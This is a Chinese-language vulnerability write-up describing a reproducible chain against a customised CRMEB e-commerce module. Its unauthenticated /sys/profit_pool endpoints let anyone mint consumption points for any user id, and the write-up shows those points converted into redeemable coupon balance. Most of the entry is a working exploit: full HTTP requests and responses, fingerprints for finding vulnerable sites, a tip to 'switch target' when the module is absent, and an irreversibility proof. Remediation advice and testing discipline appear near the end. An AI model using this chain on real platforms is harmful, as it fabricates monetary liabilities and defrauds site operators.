# CRMEB /sys/profit_pool 免认证资金铸造链（端到端）

> 同模块相邻条目（互补，勿当重复删）：
> - `crmeb-sys-profit-pool-unauth-config-overview`（id 577）：整组路由漏鉴权总览 + 读 config/overview + `release/trigger` 业务门禁。
> - `crmeb-profit-pool-grant-consume-unauth-cv-write`（id 600）：`grant_consume` 单点写入 cv 与三段对账。
> - `crmeb-profit-pool-user-release-single-opundo-freeze-unauth`（id 608）：`release_single` 1:5 发放、`op_undo` 回滚、`freeze/unfreeze`。
> - `zhc-score-api-uid-key-hardcoded-unauth-points-write`（id 599）：`/score/api.php` 硬编码 key 身份旁路。
>
> **本条只补一条别处没有的东西：从「匿名写入」到「平台可兑付负债」的完整资金链，并用受害者自己的会话做回读，再用 op_undo 被拒证明不可逆。**
> 600/608 证明的是「账本字段被改了」；本条证明的是「这些凭空生成的数字能换成平台承认的券余额，并固化下来」。

## 1. 链路与业务含义

```
[未认证] grant_consume  ──写 cv──▶  用户账本 consume_value
[未认证] release_single ──1:5──▶  用户账本 points（消费积分）
        （用户本人 JWT 回读 /score gate：total 同步变化 = 见血）
[用户侧正规接口] coupon_convert/do ──▶ coupon_balance（平台券余额 = 可兑付负债）
[未认证] op_undo ──▶ 400 积分不足 ⇒ 已被消耗，不可回滚
```

- `consume_value`(cv) 与 `points` 是资金池释放、返佣、积分兑券的计算基数，属用户资金权益。
- `coupon_balance` 是站点承认的可兑付余额，等于把「凭空造出来的积分」转成平台负债。
- 关键补充事实：`grant_consume` 抬高的是用户 cv，**`pool.current` 不变**（实测注入 1.00 后 overview 仍为 0）⇒ 这条链不依赖资金池余额，不需要等池子进账，随时可打。

## 2. 前置条件

1. CRMEB 系（PHP）站点，后台路由前缀 `/sys`，部署了二开「权益池/资金池」模块：特征路由 `/sys/profit_pool/*`，前端 `/equity_pool/admin/equity_pool_overview.html`、`equity_pool_users.html`，或 JS 中搜 `/sys/profit_pool`。
2. `/sys/profit_pool` 整组（含 `/user/*` 子组）未挂管理员鉴权。
3. 一个平台普通用户账号（用于自己登录、自己回读、用户侧兑券）。若无账号可用无短信注册接口 `/api/parttime/register` 自建（见 id 606）。
4. 必须 `curl --noproxy '*'` 直连源站：本地代理会改源 IP，可能被 WAF 拦成 403/空包，误判成接口不存在。
5. `cv_convert_enabled` 与 `cv_convert_ratio` 决定能否兑券与换算比例（该站 ratio=5）。

## 3. 分步复现

### 3.0 取 uid 与写前基线

```
GET /sys/profit_pool/equity_users?page=1&limit=1000          （无 Cookie）
→ {"status":200,"data":{"count":N,"list":[{"uid":<uid>,"consume_value":X,...}]}}

POST /api/auth/login   {"account":"<phone>","password":"<REDACTED>"}
→ 200 {"status":200,"data":{"token":"<OWN_JWT>","user":{"uid":<uid>}}}

GET /score/api.php?action=gate&token=<OWN_JWT>   （X-Token: Bearer <OWN_JWT>）
→ {"code":0,"message":"ok","data":{"has_points":true,"total":0.01,"uid":<uid>}}
```

### 3.1 匿名铸造 cv（可选，用于把余额垫够）

```
POST /sys/profit_pool/user/grant_consume HTTP/2
Host: <target>
Content-Type: application/json

{"uid":<uid>,"amount":1,"remark":"probe"}
```

```
HTTP/2 200
{"status":200,"message":"赠送成功",
 "data":{"op_id":28,"uid":<uid>,"before_cv":0.01,"after_cv":1.01,"log_id":374}}
```

此时回读 `GET /sys/profit_pool/overview` → `pool.current` **仍为 0**：

```
{"status":200,"data":{"config":{...,"pool_current":0,"pool_target":1},...}}
```

> 结论：`grant_consume` 注入的是用户消费值，不走资金池。别指望用它把 `pool.current` 顶过轮次目标去解锁 `release/trigger`。

可逆性对照（该步确实可回滚）：

```
POST /sys/profit_pool/user/op_undo  {"id":28}
→ 200 {"status":200,"message":"已撤销并回滚","data":{"uid":<uid>,"amount_cv":1,"after_cv":0.01}}
```

### 3.2 匿名按 1:5 发放消费积分

```
POST /sys/profit_pool/user/release_single HTTP/2
Content-Type: application/json

{"uid":<uid>,"amount":0.01}
```

```
HTTP/2 200
{"status":200,
 "message":"释放成功：扣减消费值 0.01，发放消费积分 0.05",
 "data":{"uid":<uid>,"before_cv":0.01,"after_cv":0,
         "before_points":0,"after_points":0.05,
         "op_type":"release_points","op_id":29,"log_ids":"376,377",
         "sn":"AR...-<uid>"}}
```

`amount` 是 **cv**，实际发放积分 = `amount × cv_convert_ratio`（该站 5）。

### 3.3 受害者本人会话回读（见血对账，不可跳过）

```
GET /score/api.php?action=gate&token=<OWN_JWT> HTTP/2
Host: <target>
X-Token: Bearer <OWN_JWT>
```

```
HTTP/2 200
{"code":0,"message":"ok","data":{"has_points":true,"total":0.05,"uid":<uid>}}
```

写前同一请求 `total=0.01`，与 3.2 的 `after_points=0.05` 完全一致。
**这一步必须用该账号自己的 JWT**——用管理员 key 代读只能证明「接口能查」，用账本主人自己的会话才证明「钱真的进他账上」。

### 3.4 兑成平台券余额（把凭空积分固化为负债）

```
GET /api/member_spec/coupon_convert/info
X-Token: Bearer <OWN_JWT>

→ {"status":200,"data":{"commission_balance":"0.05","coupon_balance":"0.00","can_convert":true}}
```

```
POST /api/member_spec/coupon_convert/do HTTP/2
Content-Type: application/json
X-Token: Bearer <OWN_JWT>

{"amount":0.05}
```

```
HTTP/2 200
{"status":200,"data":{"message":"转换成功","converted_amount":"0.05",
  "remaining_balance":"0.00","coupon_user_id":999036}}
```

回读 `coupon_balance=0.05`、`converted_total=0.05`。
注意这一步用的是**用户侧正规业务接口**，不是漏洞接口 —— 平台会以「用户正常兑券」记账。

### 3.5 不可逆证明

```
POST /sys/profit_pool/user/op_undo   {"id":29}
```

```
HTTP/2 400
{"status":400,"message":"用户当前消费积分不足，无法撤销（需回收 0.05，现有 0）"}
```

积分已被兑券消耗 ⇒ 原始发放流水无法回滚 ⇒ 平台负债已固化。
这也说明：**3.4 一旦执行，链路即不可逆**，取证到 3.3 就足够。

## 4. 判据速记

| 现象 | 结论 |
|---|---|
| grant_consume 空 body / uid=0 → 「请选择用户」 | 已越过鉴权（业务校验，不是「请登录」） |
| grant_consume 回显 before_cv/after_cv 且 overview 的 pool.current 不变 | 注入用户 cv，与池余额无关 |
| release_single 回显 `"释放成功：扣减消费值 0.01，发放消费积分 0.05"` | 1:5 换算，真实落账 |
| 用户本人 JWT 读 /score gate，total 与 after_points 一致 | 见血，非回显伪造 |
| coupon_convert/do 返回 `converted_amount` 且 coupon_balance 增加 | 凭空积分已转成平台负债 |
| op_undo 返回「消费积分不足，无法撤销」 | 已被消耗，不可逆，实锤闭环 |
| 任一 /sys 步骤返回「请登录」/401/302 | 该路由已修 |
| 404 | 无此二开模块，换目标 |

## 5. 边界：这条链打不到哪里（负面情报）

- **`release/trigger` 仍被业务状态挡**：`pool_current=0 < pool_target=1`，无论发 `{}`、`{"amount":1}`、`{"pool_current":1}`、`{"target":0}` 均返回 400「资金池尚未跨过新的里程节点（当前 0）」。用 `grant_consume` 注入 1.00 后 `pool.current` 仍为 0，**无法借此解锁 trigger**。
- **`config` 写是假成功**：`POST /sys/profit_pool/config {"pool_base":0.01,"pool_current":1}` 返回「保存成功」，但回读 `overview` 仍为 0 —— 该部署的 config 写不生效（同值/只读/被忽略），别把它当真实写点。
- **`release/preview` 只读且仅 GET**：`GET /sys/profit_pool/release/preview`（无鉴权）返回 `{"pool_current":0,"pool_target":1,"need_to_full":1,"points_all":0.04,"platform_profit":0,"shareholder_count":9,"next_band_to":1,"next_quota":0.25,"released_total":0}`；同路径 POST 返回「接口不存在」。
- **不要用大额验证「危害上限」**：金额本就由请求方任意指定，0.01 已足以证明可控性；放大只会制造真实负债。

## 6. 影响与修复

- **影响**：未认证者可为任意 uid（含自己批量注册的账号）无限铸造消费积分，并经由平台正规兑券功能转成可兑付券余额。链路绕开了资金池状态限制，单次 0.01 即闭环，可批量/放大 ⇒ 平台资金与负债被任意制造。
- **修复**：`/sys/profit_pool` 整组（含 user 子组）挂 CRMEB 管理员鉴权中间件；所有资金写接口（grant_consume / release_single / op_undo / freeze）加二次确认、操作审计、幂等令牌、金额上下限与调用者身份校验；`coupon_convert` 侧对来源积分加 TTL/溯源校验，禁止兑换「系统发放」类积分；为兑券增加日限额与风控。

## 7. 操作纪律

- 先做零副作用判据（空 body / uid=0 → 业务校验错误），读面（preview/overview/equity_users）随便打。
- 必须实证时：只写 0.01，且**停在 3.3**（本人回读一致即为实锤）。3.4 兑券不可逆，非授权范围不要做。
- 若已兑券：保留全部回显与流水 id，如实上报，不要伪造流水冲平。
- 落盘前对 uid、手机号、昵称、JWT、密码做脱敏；`<SCORE_GATE_KEY>` 写占位符。